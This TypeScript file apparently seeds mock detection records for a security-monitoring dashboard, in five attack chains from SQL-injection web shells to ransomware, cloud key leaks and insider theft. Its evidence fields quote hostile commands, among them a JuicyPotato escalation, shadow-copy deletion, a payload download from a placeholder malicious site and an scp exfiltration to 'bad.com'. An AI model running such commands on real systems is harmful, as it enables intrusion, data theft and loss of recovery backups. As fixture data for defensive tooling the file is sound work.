import type { Detection } from './types';
import { MockDB } from './MockDB';

export const initializeMockData = (db: MockDB): Detection[] => {
    const newDetections: Detection[] = [];
    const add = (data: Partial<Detection>, parentId: string | null = null): string => {
        const doc = db.create(newDetections, data as Detection, parentId);
        return doc._id;
    };

    // Scenario 1
    const r1 = add({
        name: 'Web Shell Upload via SQL Injection',
        path_name: 'initial_access/exploit_public_app',
        target: 'HR-Portal',
        ip: '10.20.1.50',
        machine_name: 'HR-WEB-01',
        severity: 'critical',
        status: 'investigating',
        detectionType: 'persistence',
        description: 'Detected .aspx file write in /images directory via POST request.',
        notes: 'Investigating source IP. Looks like an automated scanner initially.',
        evidence: { logs: ['POST /search.php?id=1 UNION SELECT... INTO OUTFILE'], files: ['logo_update.aspx'] },
    });
    const r1_c1 = add(
        {
            name: 'PowerShell Execution',
            path_name: 'execution/powershell',
            target: 'HR-Portal',
            ip: '10.20.1.50',
            machine_name: 'HR-WEB-01',
            severity: 'critical',
            status: 'open',
            detectionType: 'c2_beacon',
            description: 'Encoded PowerShell command detected.',
            notes: 'Base64 decode reveals connection to 45.33.x.x',
            evidence: { commands: ['powershell.exe -e JABjAG...'] },
        },
        r1
    );
    const r1_c1_g1 = add(
        {
            name: 'Local Recon (Whoami)',
            path_name: 'discovery/system_owner',
            target: 'HR-Portal',
            ip: '10.20.1.50',
            machine_name: 'HR-WEB-01',
            severity: 'medium',
            status: 'open',
            detectionType: 'other',
            description: 'Adversary checking privileges.',
            notes: 'Running as NETWORK SERVICE',
            evidence: { commands: ['whoami /priv', 'net user'] },
        },
        r1_c1
    );
    const r1_c1_g1_gg1 = add(
        {
            name: 'Privilege Escalation (Potato)',
            path_name: 'privilege_escalation/exploitation',
            target: 'HR-Portal',
            ip: '10.20.1.50',
            machine_name: 'HR-WEB-01',
            severity: 'high',
            status: 'open',
            detectionType: 'privilege_escalation',
            description: 'JuicyPotato exploit detected.',
            notes: 'Elevated to SYSTEM',
            evidence: { files: ['JuicyPotato.exe'], commands: ['JuicyPotato.exe -l 1337 -p cmd.exe'] },
        },
        r1_c1_g1
    );
    add(
        {
            name: 'Lateral Move to DC',
            path_name: 'lateral_movement/pass_the_hash',
            target: 'DC-01',
            ip: '10.20.1.5',
            machine_name: 'CORP-DC-01',
            severity: 'critical',
            status: 'open',
            detectionType: 'lateral_movement',
            description: 'Mimikatz dump used to move to Domain Controller.',
            notes: 'ALERT: DC Compromised.',
            evidence: { network: { domains: ['SMB Traffic 445 -> 10.20.1.5'] } },
        },
        r1_c1_g1_gg1
    );

    // Scenario 2: Phishing -> Ransomware
    const r2 = add({
        name: 'Suspicious Macro Execution',
        path_name: 'execution/user_execution',
        target: 'Workstation-Fin',
        ip: '10.50.4.12',
        machine_name: 'FIN-LPT-09',
        severity: 'high',
        status: 'resolved',
        detectionType: 'other',
        description: 'User executed macro in "Invoice_Urgent.docm".',
        notes: 'User confirmed they opened email from external sender.',
        evidence: { commands: ['winword.exe -> cmd.exe'] },
    });
    const r2_c1 = add(
        {
            name: 'Emotet Download',
            path_name: 'command_and_control/ingress',
            target: 'Workstation-Fin',
            ip: '10.50.4.12',
            machine_name: 'FIN-LPT-09',
            severity: 'high',
            status: 'resolved',
            detectionType: 'c2_beacon',
            description: 'Macro downloaded secondary payload.',
            notes: 'Emotet signature match.',
            evidence: { network: { domains: ['GET http://malicious-site.com/loader.exe'] } },
        },
        r2
    );
    const r2_c1_g1 = add(
        {
            name: 'Cobalt Strike Beacon',
            path_name: 'command_and_control/beacon',
            target: 'Workstation-Fin',
            ip: '10.50.4.12',
            machine_name: 'FIN-LPT-09',
            severity: 'critical',
            status: 'closed',
            detectionType: 'c2_beacon',
            description: 'CS Beacon detected in memory.',
            notes: 'Beaconing every 60s.',
            evidence: { logs: ['Event ID 8: CreateRemoteThread'] },
        },
        r2_c1
    );
    add(
        {
            name: 'Ryuk Ransomware',
            path_name: 'impact/data_encrypted',
            target: 'Workstation-Fin',
            ip: '10.50.4.12',
            machine_name: 'FIN-LPT-09',
            severity: 'critical',
            status: 'closed',
            detectionType: 'other',
            description: 'Files renamed to .RYK',
            notes: 'Machine isolated.',
            evidence: { files: ['RyukReadMe.txt'] },
        },
        r2_c1_g1
    );

    // Scenario 3: Cloud IAM Leak
    const r3 = add({
        name: 'AWS Access Key Leak',
        path_name: 'initial_access/valid_accounts',
        target: 'AWS-Console',
        ip: '172.16.0.1',
        machine_name: 'Cloud-Logs',
        severity: 'critical',
        status: 'open',
        detectionType: 'other',
        description: 'Root access key used from anomalous IP.',
        notes: 'Key was committed to public GitHub repo.',
        evidence: { logs: ['CloudTrail: ConsoleLogin Success (Root)'] },
    });
    const r3_c1 = add(
        {
            name: 'S3 Bucket Enumeration',
            path_name: 'discovery/cloud_service_discovery',
            target: 'AWS-API',
            ip: 'N/A',
            machine_name: 'Cloud-Logs',
            severity: 'medium',
            status: 'open',
            detectionType: 'data_exfiltration',
            description: 'ListBuckets API call from unknown IP.',
            notes: 'Enumerating storage.',
            evidence: { commands: ['aws s3 ls'] },
        },
        r3
    );
    const r3_c1_g1 = add(
        {
            name: 'Data Exfiltration (S3)',
            path_name: 'exfiltration/transfer_cloud',
            target: 'S3-Customer-Data',
            ip: 'N/A',
            machine_name: 'S3-Bucket',
            severity: 'critical',
            status: 'open',
            detectionType: 'data_exfiltration',
            description: 'Mass download of Sensitive bucket.',
            notes: '150GB transfer out.',
            evidence: { logs: ['GetObject (All)'] },
        },
        r3_c1
    );
    add(
        {
            name: 'Compute Instance Termination',
            path_name: 'impact/resource_hijacking',
            target: 'EC2-Prod',
            ip: 'N/A',
            machine_name: 'EC2-Fleet',
            severity: 'high',
            status: 'open',
            detectionType: 'other',
            description: 'Attacker terminating instances to hide tracks.',
            notes: 'Production outage triggered.',
            evidence: { commands: ['aws ec2 terminate-instances'] },
        },
        r3_c1_g1
    );

    // Scenario 4: Supply Chain Attack
    const r4 = add({
        name: 'Malicious Software Update',
        path_name: 'initial_access/supply_chain',
        target: 'Dev-Laptop',
        ip: '192.168.10.101',
        machine_name: 'DEV-001',
        severity: 'medium',
        status: 'investigating',
        detectionType: 'other',
        description: 'Unsigned binary executed after update.',
        notes: 'Vendor notification of compromise received.',
        evidence: { files: ['updater_v2.exe'] },
    });
    const r4_c1 = add(
        {
            name: 'DLL Sideloading',
            path_name: 'defense_evasion/hijack_execution_flow',
            target: 'Dev-Laptop',
            ip: '192.168.10.101',
            machine_name: 'DEV-001',
            severity: 'high',
            status: 'investigating',
            detectionType: 'persistence',
            description: 'Legitimate app loaded malicious DLL.',
            notes: 'version.dll spoofed.',
            evidence: { files: ['C:\\Program Files\\App\\version.dll'] },
        },
        r4
    );
    const r4_c1_g1 = add(
        {
            name: 'C2 Beacon',
            path_name: 'command_and_control/web_service',
            target: 'Dev-Laptop',
            ip: '192.168.10.101',
            machine_name: 'DEV-001',
            severity: 'high',
            status: 'investigating',
            detectionType: 'c2_beacon',
            description: 'Traffic to unknown IP.',
            notes: 'HTTPS traffic with unique JA3 hash.',
            evidence: { network: { domains: ['45.55.x.x'] } },
        },
        r4_c1
    );
    add(
        {
            name: 'Shadow Copy Deletion',
            path_name: 'impact/inhibit_system_recovery',
            target: 'Dev-Laptop',
            ip: '192.168.10.101',
            machine_name: 'DEV-001',
            severity: 'critical',
            status: 'investigating',
            detectionType: 'other',
            description: 'vssadmin delete shadows.',
            notes: 'Precursor to ransomware.',
            evidence: { commands: ['vssadmin delete shadows /all'] },
        },
        r4_c1_g1
    );

    // Scenario 5: Insider Threat
    const r5 = add({
        name: 'Impossible Travel (VPN)',
        path_name: 'initial_access/valid_accounts',
        target: 'VPN-GW',
        ip: '192.168.100.1',
        machine_name: 'VPN-01',
        severity: 'medium',
        status: 'open',
        detectionType: 'other',
        description: 'Login from North Korea.',
        notes: 'User is physically in New York.',
        evidence: { logs: ['Radius Auth Success'] },
    });
    const r5_c1 = add(
        {
            name: 'Git Repo Archive',
            path_name: 'collection/archive',
            target: 'Git-Server',
            ip: '10.5.5.5',
            machine_name: 'GIT-01',
            severity: 'high',
            status: 'open',
            detectionType: 'data_exfiltration',
            description: 'User archived entire repo.',
            notes: 'Zip file created in /tmp',
            evidence: { commands: ['tar -czvf source.tar.gz /src'] },
        },
        r5
    );
    add(
        {
            name: 'SCP Exfiltration',
            path_name: 'exfiltration/scp',
            target: 'Git-Server',
            ip: '10.5.5.5',
            machine_name: 'GIT-01',
            severity: 'critical',
            status: 'open',
            detectionType: 'data_exfiltration',
            description: 'File transferred via SSH.',
            notes: 'Transfer to external drop zone.',
            evidence: { commands: ['scp source.tar.gz user@bad.com:/tmp'] },
        },
        r5_c1
    );

    return newDetections;
};

